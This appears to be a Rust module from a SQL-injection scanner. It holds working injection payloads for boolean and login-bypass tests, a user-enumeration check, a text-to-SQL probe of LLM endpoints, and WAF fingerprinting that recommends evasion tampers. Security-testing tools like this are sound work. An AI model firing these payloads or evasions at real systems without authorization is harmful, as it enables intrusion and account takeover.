//! Alternate identities (tenant B, admin trigger) built without ever
//! mixing base credentials into them.

use crate::prelude::*;

pub(crate) fn alternate_identity_headers(
    cfg: &Config,
    extra_headers: &[(String, String)],
    extra_cookies: &[String],
) -> Option<Vec<(String, String)>> {
    if extra_headers.is_empty() && extra_cookies.is_empty() {
        return None;
    }
    let mut headers: Vec<(String, String)> = cfg
        .headers
        .iter()
        .filter(|(k, _)| {
            !k.eq_ignore_ascii_case("cookie") && !k.eq_ignore_ascii_case("authorization")
        })
        .cloned()
        .collect();
    headers.extend(extra_headers.iter().cloned());
    merge_cookies(&mut headers, extra_cookies);
    Some(headers)
}

pub(crate) fn tenant_b_identity_headers(cfg: &Config) -> Option<Vec<(String, String)>> {
    alternate_identity_headers(cfg, &cfg.tenant_b_headers, &cfg.tenant_b_cookies)
}

/// Trigger identity (e.g. admin) for second-order templates and the
/// canary graph. Base credentials are stripped, never mixed in.
pub(crate) fn trigger_identity_headers(cfg: &Config) -> Option<Vec<(String, String)>> {
    alternate_identity_headers(cfg, &cfg.trigger_headers, &cfg.trigger_cookies)
}

impl Scanner<'_> {
    /// Generalized multi-identity differential: fetch the target
    /// baseline under base and every named identity (base credentials
    /// stripped, never mixed), twice each. An identity whose view
    /// reproducibly diverges from base (cluster sim < 0.50) while
    /// base stays stable is reported: content seen by one identity
    /// and not another is the authorization surface to hunt next.
    pub(crate) fn scan_identity_differential(&mut self) -> Result<Finding, String> {
        let (url, body) = self.request_parts(None, None, None);
        let (_, base1) = self.fetch_parts_h(url.clone(), body.clone(), None)?;
        let (_, base2) = self.fetch_parts_h(url.clone(), body.clone(), None)?;
        let base_stable = similarity_cluster(&base1, &base2);
        let mut finding = Finding {
            param: "identities [differential]".to_string(),
            score: 0,
            evidence: vec![format!(
                "base view stable across repeats (cluster sim {base_stable:.2})"
            )],
            proof: vec![],
        };
        for (name, cookie) in self.cfg.identities.clone() {
            let headers = alternate_identity_headers(self.cfg, &[], &[cookie]).unwrap_or_default();
            let (_, view1) = self.fetch_parts_h(url.clone(), body.clone(), Some(&headers))?;
            let (_, view2) = self.fetch_parts_h(url.clone(), body.clone(), Some(&headers))?;
            let sim_base = similarity_cluster(&base1, &view1);
            let sim_self = similarity_cluster(&view1, &view2);
            if base_stable >= 0.85 && sim_self >= 0.85 && sim_base < 0.50 {
                finding.score = finding.score.max(70);
                finding.evidence.push(format!(
                    "identity {name} sees a different view than base (sim {sim_base:.2}, self-stable {sim_self:.2}, reproduced twice)"
                ));
            } else {
                finding.evidence.push(format!(
                    "identity {name} view matches base (sim {sim_base:.2})"
                ));
            }
        }
        Ok(finding)
    }
}

impl Scanner<'_> {
    /// Variant hunting post-patch: a fix usually closes one context
    /// (single-quote string) and leaves siblings open (double-quote,
    /// backtick/bracket identifier, OR, rebalanced parens, numeric
    /// arithmetic). Test every sibling context with the same A/B
    /// oracle; a confirmed sibling is a patch bypass candidate.
    pub(crate) fn scan_variants(&mut self, param: &TargetParam) -> Result<Finding, String> {
        let v = &param.value;
        let pairs: Vec<(&str, String, String)> = vec![
            (
                "variant/double-quote",
                format!("{v}\" AND \"1\"=\"1"),
                format!("{v}\" AND \"1\"=\"2"),
            ),
            (
                "variant/backtick",
                format!("{v}` AND `1`=`1"),
                format!("{v}` AND `1`=`2"),
            ),
            (
                "variant/or",
                format!("{v}' OR '1'='1"),
                format!("{v}' OR '1'='2"),
            ),
            (
                "variant/paren2",
                format!("{v}')) AND (('1'='1"),
                format!("{v}')) AND (('1'='2"),
            ),
            (
                "variant/comment",
                format!("{v}' AND 1=1-- -"),
                format!("{v}' AND 1=2-- -"),
            ),
            ("variant/numeric-arith", format!("{v}+0"), format!("{v}+1")),
            (
                "variant/direction",
                format!("{v} ASC-- -"),
                format!("{v} DESC-- -"),
            ),
        ];
        let mut baselines = Vec::new();
        for _ in 0..2 {
            let (_, fp) = self.fetch_baseline()?;
            baselines.push(fp);
        }
        let mut finding = Finding {
            param: "variants [post-patch]".to_string(),
            score: 0,
            evidence: vec![],
            proof: vec![],
        };
        for (label, t, f) in &pairs {
            let (evidence, _rounds, confirmed) =
                self.boolean_pair_adaptive(param, &baselines, label, t, f, false)?;
            if confirmed {
                finding.score = 70;
                finding.evidence.push(format!(
                    "patch-bypass variant confirmed via {label}: sibling context still injectable"
                ));
                if let Some(ev) = evidence {
                    finding.evidence.push(ev);
                }
                finding.proof = vec![
                    format!("# baseline\n{}", self.curl_for(param, v)),
                    format!("# true ({label})\n{}", self.curl_for(param, t)),
                    format!("# false ({label})\n{}", self.curl_for(param, f)),
                ];
                return Ok(finding);
            }
        }
        finding.evidence.push(
            "no sibling-context variant confirmed (double-quote, backtick, OR, paren2, comment, numeric-arith, direction)"
                .to_string(),
        );
        Ok(finding)
    }
}

impl Scanner<'_> {
    /// Auth differential on a login surface. Baseline is the
    /// wrong-credentials response. A bypass pair is confirmed when
    /// the true variant reproducibly diverges from baseline (success
    /// view) while the false variant stays baseline-like. Separately,
    /// a reproducible divergence between the supplied user and a
    /// nonexistent user is an enumeration oracle (POSSIBLE).
    pub(crate) fn scan_auth_differential(
        &mut self,
        param: &TargetParam,
    ) -> Result<Finding, String> {
        let v = param.value.clone();
        let mut baselines = Vec::new();
        for _ in 0..2 {
            let (_, fp) = self.fetch_baseline()?;
            baselines.push(fp);
        }
        let mut finding = Finding {
            param: "auth [differential]".to_string(),
            score: 0,
            evidence: vec![],
            proof: vec![],
        };
        let pairs: Vec<(&str, String, String)> = vec![
            (
                "auth/or-comment",
                format!("{v}' OR '1'='1'-- -"),
                format!("{v}' AND '1'='2'-- -"),
            ),
            (
                "auth/comment",
                format!("{v}'-- -"),
                format!("{v}' AND '1'='2'-- -"),
            ),
            (
                "auth/or-paren",
                format!("{v}') OR ('1'='1'-- -"),
                format!("{v}') AND ('1'='2'-- -"),
            ),
            (
                "auth/double-quote",
                format!("{v}\" OR \"1\"=\"1\"-- -"),
                format!("{v}\" AND \"1\"=\"2\"-- -"),
            ),
        ];
        for (label, t, f) in &pairs {
            let mut true_views = Vec::new();
            let mut false_views = Vec::new();
            for _ in 0..2 {
                let (_, fp) = self.fetch_value(param, t)?;
                true_views.push(fp);
                let (_, fp) = self.fetch_value(param, f)?;
                false_views.push(fp);
            }
            let true_diverges = true_views
                .iter()
                .all(|tv| baselines.iter().all(|b| similarity_cluster(b, tv) < 0.50));
            let true_stable = similarity_cluster(&true_views[0], &true_views[1]) >= 0.85;
            // False variant may land on a different error view
            // (e.g. "no such user"); what matters is it never
            // reaches the true variant's success view.
            let false_like_base = false_views.iter().all(|fv| {
                true_views
                    .iter()
                    .all(|tv| similarity_cluster(tv, fv) < 0.50)
            });
            if true_diverges && true_stable && false_like_base {
                finding.score = 70;
                finding.evidence.push(format!(
                    "auth bypass differential via {label}: true variant leaves the wrong-credentials view reproducibly, false variant stays baseline-like"
                ));
                finding.proof = vec![
                    format!(
                        "# baseline (wrong credentials)\n{}",
                        self.curl_for(param, &v)
                    ),
                    format!("# true ({label})\n{}", self.curl_for(param, t)),
                    format!("# false ({label})\n{}", self.curl_for(param, f)),
                ];
                return Ok(finding);
            }
        }
        // Enumeration oracle: supplied user vs nonexistent user.
        let ghost = format!("{v}-nonexistent-{}", std::process::id());
        let mut ghost_views = Vec::new();
        for _ in 0..2 {
            let (_, fp) = self.fetch_value(param, &ghost)?;
            ghost_views.push(fp);
        }
        let enum_diverges = ghost_views
            .iter()
            .all(|gv| baselines.iter().all(|b| similarity_cluster(b, gv) < 0.85));
        let ghost_stable = similarity_cluster(&ghost_views[0], &ghost_views[1]) >= 0.85;
        if enum_diverges && ghost_stable {
            finding.score = 35;
            finding.evidence.push(
                "user enumeration oracle: supplied user and nonexistent user return reproducibly different views"
                    .to_string(),
            );
        } else {
            finding
                .evidence
                .push("no auth bypass pair and no enumeration divergence measured".to_string());
        }
        Ok(finding)
    }
}

impl Scanner<'_> {
    /// Text-to-SQL differential: canary questions whose true/false
    /// variants should return baseline-like vs empty results if the
    /// model-generated SQL honors the injected condition. Capped at
    /// POSSIBLE (35): an LLM can mimic the differential without SQL.
    pub(crate) fn scan_ai_differential(&mut self, param: &TargetParam) -> Result<Finding, String> {
        let (url, body) = self.request_parts(None, None, None);
        let (_, base) = self.fetch_parts_h(url, body, None)?;
        let pairs = [
            ("show all rows where 1=1", "show all rows where 1=2"),
            (
                "list records and include every row",
                "list records but exclude every row where id=id",
            ),
        ];
        let mut finding = Finding {
            param: "ai [text-to-sql]".to_string(),
            score: 0,
            evidence: vec![],
            proof: vec![],
        };
        for (true_q, false_q) in pairs {
            let (url, body) = self.request_parts(Some((param, true_q)), None, None);
            let (_, true_view) = self.fetch_parts_h(url, body, None)?;
            let (url, body) = self.request_parts(Some((param, false_q)), None, None);
            let (_, false_view) = self.fetch_parts_h(url, body, None)?;
            let sim_true = similarity_cluster(&base, &true_view);
            let sim_false = similarity_cluster(&base, &false_view);
            if sim_true >= 0.85 && sim_false < 0.50 {
                finding.score = 35;
                finding.evidence.push(format!(
                    "text-to-SQL canary differential: true question ~baseline (sim {sim_true:.2}), false diverges (sim {sim_false:.2}); capped POSSIBLE, manual confirmation required"
                ));
                return Ok(finding);
            }
        }
        finding
            .evidence
            .push("no text-to-SQL canary differential".to_string());
        Ok(finding)
    }
}

impl Scanner<'_> {
    /// WAF fingerprint, measured not guessed: send a classic payload
    /// and each tamper variant, record which are blocked (403/406/429
    /// or block-page signature) and which pass, classify the WAF
    /// family from block-page signatures, and recommend the tamper
    /// that measurably passes.
    pub(crate) fn scan_waf_fingerprint(&mut self, param: &TargetParam) -> Result<Finding, String> {
        let payload = format!("{}' AND '1'='1", param.value);
        let variants: Vec<(String, String)> = vec![
            ("plain".into(), payload.clone()),
            (
                "space2comment".into(),
                tamper_value(&payload, &["space2comment".into()]),
            ),
            (
                "randomcase".into(),
                tamper_value(&payload, &["randomcase".into()]),
            ),
            (
                "between".into(),
                tamper_value(&payload, &["between".into()]),
            ),
            (
                "charencode".into(),
                tamper_value(&payload, &["charencode".into()]),
            ),
        ];
        let mut finding = Finding {
            param: "waf [fingerprint]".to_string(),
            score: 0,
            evidence: vec![],
            proof: vec![],
        };
        let mut passing: Vec<String> = Vec::new();
        let mut blocked_plain = false;
        for (name, value) in variants {
            let (url, body) = self.request_parts(Some((param, &value)), None, None);
            let (resp, _) = self.fetch_parts_h(url, body, None)?;
            let lower = resp.body.to_ascii_lowercase();
            let family = if lower.contains("cloudflare") {
                "Cloudflare"
            } else if lower.contains("modsecurity") || lower.contains("mod_security") {
                "ModSecurity"
            } else if lower.contains("akamai") {
                "Akamai"
            } else if lower.contains("imperva") || lower.contains("incapsula") {
                "Imperva"
            } else if lower.contains("aws waf") || lower.contains("awswaf") {
                "AWS WAF"
            } else if lower.contains("blocked") || lower.contains("forbidden") {
                "generic block page"
            } else {
                "unknown"
            };
            let blocked = matches!(resp.status, 403 | 406 | 429) || family != "unknown";
            if name == "plain" {
                blocked_plain = blocked;
                finding.evidence.push(format!(
                    "plain payload: status {} ({})",
                    resp.status,
                    if blocked { "blocked" } else { "passed" }
                ));
                if blocked {
                    finding
                        .evidence
                        .push(format!("WAF family signature: {family}"));
                }
            } else if blocked {
                finding
                    .evidence
                    .push(format!("tamper {name}: blocked (status {})", resp.status));
            } else {
                passing.push(name.clone());
                finding
                    .evidence
                    .push(format!("tamper {name}: passed (status {})", resp.status));
            }
        }
        if blocked_plain && !passing.is_empty() {
            finding.score = 35;
            finding.evidence.push(format!(
                "measured evasion: use --tamper {} (plain blocked, variant passed)",
                passing.join(",")
            ));
        } else if !blocked_plain {
            finding
                .evidence
                .push("no WAF block measured on classic payload".to_string());
        } else {
            finding
                .evidence
                .push("all measured tamper variants blocked".to_string());
        }
        Ok(finding)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn trigger_identity_strips_base_credentials() {
        let mut cfg = Config {
            url: Url {
                scheme: "http".into(),
                host: "127.0.0.1".into(),
                port: 18080,
                path: "/".into(),
                params: vec![],
            },
            method: "GET".into(),
            body: None,
            headers: vec![
                ("Cookie".into(), "session=user".into()),
                ("Authorization".into(), "Bearer user".into()),
                ("X-Trace".into(), "1".into()),
            ],
            cookies: vec![],
            insecure: false,
            only_param: None,
            authorized: false,
            orm_probes: false,
            header_probes: false,
            ai_probes: false,
            waf_probe: false,
            variants: false,
            auth_probes: false,
            so_id: false,
            budget: None,
            proxy: None,
            login_url: None,
            login_data: None,
            session_file: None,
            app_model: None,
            tamper: vec![],
            oob_listen: None,
            oob_host: None,
            render_cmd: None,
            orm_relations: vec![],
            orm_relation_root: vec![],
            cross_canaries: vec![],
            tenant_b_headers: vec![],
            tenant_b_cookies: vec![],
            second_order: None,
            allow_timing: false,
            deep: false,
            threads: 1,
            delay_ms: 0,
            repeats: 2,
            out: None,
            json_output: false,
            quiet: false,
            verbose: false,
            color: None,
            crawl: true,
            crawl_depth: 2,
            crawl_max_pages: 50,
            canary_graph: true,
            api_discovery: false,
            trigger_headers: vec![],
            trigger_cookies: vec![],
            identities: vec![],
            command: CommandKind::Legacy,
        };
        // No trigger identity supplied: single-identity graph.
        assert!(trigger_identity_headers(&cfg).is_none());
        cfg.trigger_cookies = vec!["session=admin".into()];
        let headers = trigger_identity_headers(&cfg).unwrap();
        assert!(headers
            .iter()
            .any(|(k, v)| k == "Cookie" && v == "session=admin"));
        assert!(headers.iter().any(|(k, v)| k == "X-Trace" && v == "1"));
        // Base credentials are stripped, never mixed into the admin identity.
        assert!(!headers.iter().any(|(_, v)| v.contains("session=user")));
        assert!(!headers
            .iter()
            .any(|(k, _)| k.eq_ignore_ascii_case("authorization")));
        // An explicit trigger Authorization replaces the base one.
        cfg.trigger_headers = vec![("Authorization".into(), "Bearer admin".into())];
        let headers = trigger_identity_headers(&cfg).unwrap();
        assert!(headers
            .iter()
            .any(|(k, v)| k == "Authorization" && v == "Bearer admin"));
        assert!(!headers.iter().any(|(_, v)| v.contains("Bearer user")));
    }
}
